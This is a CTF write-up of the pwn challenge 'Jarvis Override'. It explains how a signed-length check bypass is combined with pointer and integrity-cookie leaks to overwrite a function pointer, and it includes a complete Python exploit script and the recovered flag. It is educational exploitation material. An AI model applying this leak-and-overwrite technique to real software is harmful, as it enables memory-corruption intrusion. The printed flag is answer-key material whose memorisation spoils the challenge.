# Jarvis Override

**L3m0nCTF 2026**

**Category:** Pwn  
**Challenge:** Jarvis Override  

### Overview

The challenge provides a stripped, dynamically linked x86-64 PIE executable implementing a JARVIS-themed menu for protocols, commands, and tokens. The remote service first requires a SHA-256 proof of work, after which I can allocate objects, edit commands, revoke tokens, and attempt to execute commands. My goal was to reach the hidden core-override routine and recover the flag from the remote instance.

The binary contained several memory-safety issues. I verified a token double-free and a cross-type use-after-free during reconnaissance, but the final exploit did not depend on heap grooming. Instead, I combined an integer signedness bug in `Edit Command` with two information leaks to overwrite a protected function pointer without breaking the integrity check.

```text
Authenticate with SHA-256 proof of work
    → leak the Protocol callback and calculate the PIE base
    → leak the Command integrity cookie
    → bypass the signed payload-length check with -1
    → write authorization word, original cookie, and callback
    → redirect Execute Command to the core-override routine
    → recover the remote flag
```

### Binary and service reconnaissance

I inspected the supplied `jarvis` ELF. It was a stripped 64-bit PIE executable, with a menu containing the following options:

```text
1. Register Protocol
2. Issue Command
3. Generate Token
4. Revoke Token
5. Edit Command
6. Show Protocol
7. Show Command
8. Execute Command
9. Override Core
10. Exit
```

Before using the menu, the server presents a random hexadecimal token and requires a printable, whitespace-free suffix `S` (1–32 characters) satisfying:

```text
sha256(token || S) begins with 21 zero bits
```

I solved the proof of work by enumerating hexadecimal counters and checking the high bits of the digest:

```python
for i in range(20_000_000):
    candidate = format(i, "x").encode()
    digest = hashlib.sha256(token + candidate).digest()
    if int.from_bytes(digest, "big") >> (256 - 21) == 0:
        break
```

Each fresh connection has its own token and memory layout. I therefore implemented the PoW solver and address leaks in the final script rather than reusing process-specific values.

### Investigating the command buffer

I first checked how `Edit Command` handled different payload lengths. Editing a 16-byte command with a four-byte replacement changed only its first four bytes; the original suffix remained. Boundary tests then established the exact positive-size limit:

| Payload length | Observed behavior |
|---|---|
| 23 | Accepted; 23 bytes displayed |
| 24 | Accepted; 32 bytes displayed |
| 25 | Rejected before reading new data |

The 24-byte case was especially useful. Repeating it in three separate processes consistently printed eight additional bytes after the 24 controlled characters, with different trailing bytes each time. The output format was `%.32s`, and the Command object held more than its 24-byte text field, so this was an **intra-object disclosure of adjacent fields**, not proof of a read beyond the complete heap allocation.

```text
[COMMAND] queued: BBBBBBBBBBBBBBBBBBBBBBBB<8 additional bytes>
```

Those eight bytes later gave me the per-process integrity cookie needed to survive the command-execution check.

### Confirming the heap bugs

While auditing object lifetimes, I found that `Revoke Token` freed its allocation without clearing the corresponding table entry. Revoking the same token twice produced:

```text
free(): double free detected in tcache 2
PROCESS_RETURN_CODE: -6
```

I then created Token A at index 0, revoked it, and created Token B at index 1. Revoking index 0 succeeded, whereas subsequently revoking index 1 triggered another double-free abort. This strongly supported reuse of the same heap allocation through two live table entries.

I also tested cross-type reuse. After creating and revoking a token, I allocated a Command; then I revoked the stale token index once more. The Command's displayed content changed:

```text
Before: HEAP_ALIAS_TEST
After:  b3 fa ee d7 b0 55  (allocator-dependent bytes)
```

This was strong evidence of a stale token reference affecting a newly allocated Command. I kept this finding separate from the final solution because the more direct signed-length bug made exploitation simpler and deterministic.

### The signed-length validation bypass

The disassembly of `Edit Command` exposed the decisive flaw:

```asm
2420: mov eax, DWORD PTR [rbp-0x8]
2423: cmp eax, 0x18
2426: jle 2439
...
244d: mov eax, DWORD PTR [rbp-0x8]
2450: mov ecx, eax
...
246a: mov esi, ecx
246f: call 231f
```

The check rejects lengths greater than `0x18` (24), but `jle` compares **signed** integers. Consequently, `-1` passes the check. The helper at `0x231f` forwards the value to `read(0, buffer, size)`, where the length is interpreted as an unsigned `size_t`.

I validated the behavior locally before trying a larger payload. With `Payload length: -1`, JARVIS continued to `New command data:` and returned `Command updated.` I then sent 32 controlled bytes, `A * 24 + B * 8`, and read the Command back:

```text
NEGATIVE_LENGTH_ACCEPTED=True
COMMAND_UPDATE_REACHED=True
OBSERVED_LENGTH: 32
MARKER_A_24: True
MARKER_B_8: True
PAYLOAD_MATCH: True
RESULT=CONTROLLED_CROSS_FIELD_WRITE
```

This confirmed controlled writing beyond the 24-byte text field, reaching the adjacent integrity field. It was not merely an input-validation discrepancy.

### Command object layout and integrity check

From the object allocation and execution disassembly, I reconstructed the relevant layout:

```text
Offset    Size    Field
+0x00     0x18    Command text
+0x18     0x08    Integrity cookie
+0x20     0x08    Function pointer / callback
--------------------------------------------
Total     0x28    Allocated Command object
```

`Execute Command` first compares the qword at `+0x18` with a process-global expected value. It only loads and invokes the callback at `+0x20` if that comparison passes:

```asm
26b2: mov rdx, QWORD PTR [rax+0x18]
26b6: mov rax, QWORD PTR [rip+0x2b33]
26bd: cmp rdx, rax
26c0: je  26d3
...
26eb: mov rdx, QWORD PTR [rax+0x20]
270a: call rdx
```

Overwriting the callback alone would corrupt the cookie and trigger the message `Command block failed its integrity check. Not dispatching.` I needed to preserve the correct eight-byte value, so I used the full-length Command display as a cookie disclosure before overflowing it.

### Leaking a PIE address through Protocol

PIE prevented me from hard-coding the absolute address of the override function. I used a separate information disclosure in the Protocol object to recover a code pointer.

I registered a Protocol with a 16-byte name (`P * 16`) and version `18446744073709551615` (`UINT64_MAX`). Displaying the object printed the name followed by eight `0xff` bytes and bytes from the adjacent callback pointer. The first six pointer bytes were sufficient to reconstruct the userspace address in the observed process. The reconstruction below appends two zero bytes because the leaked pointer occupied the lower canonical address range on this x86-64 Linux instance; this is an observed address-layout assumption, not a universal guarantee for every x86-64 process:

```python
callback = int.from_bytes(leaked_pointer_bytes + b"\x00\x00", "little")
pie_base = callback - 0x1da0
win = pie_base + 0x1e3a
```

The offsets came from the supplied ELF: `0x1da0` for the Protocol callback and `0x1e3a` for the hidden override routine. I checked that the computed PIE base was positive and page-aligned before building the final payload.

### Reaching the core-override routine

The target function at PIE-relative offset `0x1e3a` does not immediately print the flag. It first reads a qword at `object + 0x10` and checks it against a fixed authorization word:

```asm
1e50: mov    rax, QWORD PTR [rbp-0x98]
1e57: add    rax, 0x10
1e63: mov    rax, QWORD PTR [rax]
1e66: movabs rdx, 0x9c4e17b3a5d2680f
1e70: cmp    rax, rdx
```

The crucial detail is that the same Command object used for the indirect call is passed as the function argument. I could therefore place the required authorization word at `+0x10` while restoring the integrity cookie at `+0x18` and overwriting the callback at `+0x20`.

The final payload was exactly 40 bytes:

```python
payload = (
    b"Z" * 16
    + struct.pack("<Q", 0x9c4e17b3a5d2680f)
    + leaked_cookie
    + struct.pack("<Q", pie_base + 0x1e3a)
)
assert len(payload) == 40
```

I validated the redirect against the local binary. It reached the authorization-gated flag-reading routine and printed:

```text
[JARVIS] Core override failed - flag offline.
```

This was expected locally because the challenge's flag file at `/app/flag.txt` was not present. The message showed that the overwritten callback had reached the intended routine, rather than crashing or failing the cookie check. A flag-like literal also appeared in the binary's strings, but I did not use it as the submitted solution.

### Exploit flow

1. Solve the SHA-256 proof of work to authenticate with the service.
2. Register a full-length Protocol with `UINT64_MAX` as its version, leaking the adjacent callback pointer.
3. Calculate the PIE base from the leaked callback address and determine the runtime address of the core-override routine.
4. Create and display a 24-byte Command to recover the eight-byte integrity cookie.
5. Exploit the signed-length validation flaw in `Edit Command` by supplying `-1`, allowing a 40-byte payload to overwrite adjacent fields.
6. Preserve the authorization word and integrity cookie while redirecting the Command callback to the hidden routine.
7. Execute the modified Command, pass the integrity check, and recover the flag from the remote instance.

### Complete exploit

The following is the complete Python solver for the instance I used. It relies only on the Python standard library. It solves a fresh PoW and derives fresh PIE and cookie values on each connection; it does not require the auxiliary double-free or use-after-free path.

**Requirements:** Python 3 and network access to the official CTF instance. Save this script as `exploit.py`. The host and port reflect the successful instance and may change if the organizers restart it.

```python
#!/usr/bin/env python3
import hashlib
import re
import select
import socket
import struct
import time

HOST, PORT = 'h1.inst.l3m0nctf.xyz', 30010
P64 = lambda x: struct.pack('<Q', x)
U64 = lambda x: struct.unpack('<Q', x)[0]


class BufferedSocket:
    def __init__(self, sock):
        self.sock = sock
        self.pending = bytearray()

    def sendall(self, data):
        self.sock.sendall(data)

    def recvuntil(self, marker, timeout=12):
        deadline = time.monotonic() + timeout
        while True:
            pos = self.pending.find(marker)
            if pos >= 0:
                end = pos + len(marker)
                result = bytes(self.pending[:end])
                del self.pending[:end]
                return result

            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise TimeoutError(
                    f'Missing {marker!r}: {bytes(self.pending[-150:])!r}'
                )
            if not select.select([self.sock], [], [], min(.1, remaining))[0]:
                continue
            chunk = self.sock.recv(8192)
            if not chunk:
                raise EOFError(
                    f'Connection closed before {marker!r}: '
                    f'{bytes(self.pending[-150:])!r}'
                )
            self.pending.extend(chunk)

    def senduntil(self, data, marker):
        self.sendall(data)
        return self.recvuntil(marker)


def solve_pow(banner):
    token = re.search(rb'token: ([0-9a-fA-F]+)', banner).group(1)
    bits = int(re.search(rb'begins with (\d+) zero bits', banner).group(1))
    for i in range(20_000_000):
        candidate = f'{i:x}'.encode()
        h = hashlib.sha256(token + candidate).digest()
        if int.from_bytes(h, 'big') >> (256 - bits) == 0:
            return candidate
    raise RuntimeError('PoW search exhausted')


with socket.create_connection((HOST, PORT), timeout=10) as sock:
    s = BufferedSocket(sock)
    banner = s.recvuntil(b'auth> ')
    out = s.senduntil(solve_pow(banner) + b'\n', b'\n> ')
    assert b'Caller authenticated' in out

    # Protocol object -> PIE disclosure.
    s.senduntil(b'1\n', b'Protocol name: ')
    s.senduntil(b'P' * 16, b'Version: ')
    s.senduntil(b'18446744073709551615\n', b'\n> ')
    s.senduntil(b'6\n', b'Protocol index: ')
    out = s.senduntil(b'0\n', b'\n> ')
    raw = out.split(b'[PROTOCOL] active: ', 1)[1]
    assert raw.startswith(b'P' * 16 + b'\xff' * 8)
    callback = U64(raw[24:30] + b'\x00\x00')
    pie = callback - 0x1da0
    assert pie > 0 and pie % 0x1000 == 0
    print('[+] PIE base:', hex(pie))

    # Full command name -> integrity cookie disclosure.
    s.senduntil(b'2\n', b'Command: ')
    s.senduntil(b'C' * 24, b'\n> ')
    s.senduntil(b'7\n', b'Command index: ')
    out = s.senduntil(b'0\n', b'\n> ')
    raw = out.split(b'[COMMAND] queued: ', 1)[1]
    assert raw.startswith(b'C' * 24)
    cookie = raw[24:32]
    assert len(cookie) == 8 and raw[32:34] == b'\n\n'
    print('[+] Cookie:', cookie.hex())

    # Signed length bypass -> overwrite cookie and callback.
    payload = (
        b'Z' * 16
        + P64(0x9c4e17b3a5d2680f)
        + cookie
        + P64(pie + 0x1e3a)
    )
    assert len(payload) == 40
    s.senduntil(b'5\n', b'Command index: ')
    s.senduntil(b'0\n', b'Payload length: ')
    s.senduntil(b'-1\n', b'New command data: ')
    out = s.senduntil(payload, b'\n> ')
    assert b'Command updated.' in out

    # Invoke overwritten callback.
    s.senduntil(b'8\n', b'Command index: ')
    s.sendall(b'0\n')
    out = s.recvuntil(b'\n> ')
    print(out.decode('utf-8', 'backslashreplace'))
```

The remote exploit returned the accepted flag:

```text
L3m0n{31214b056cd49f301e87c2090927dc14}
```

### Flag

```text
L3m0n{31214b056cd49f301e87c2090927dc14}
```

### Takeaway

The successful attack was a chain of **two adjacent-field disclosures and one signedness-based overflow**, not a direct bypass of PIE or a conventional heap exploit. The Protocol leak revealed the runtime image base, while the Command leak exposed the integrity cookie. Passing `-1` as an edit length made a controlled 40-byte write possible despite the nominal 24-byte limit. By preserving the cookie and placing the expected authorization word at the correct offset, I could redirect the protected callback to the flag-reading routine.

The double-free and cross-type use-after-free were genuine findings during analysis, but they were not required for the final solve. The decisive lesson was to treat the object's full layout and its signed-versus-unsigned length handling as one exploitable primitive: the guard protected only positive lengths, while the underlying read accepted a much larger unsigned count.
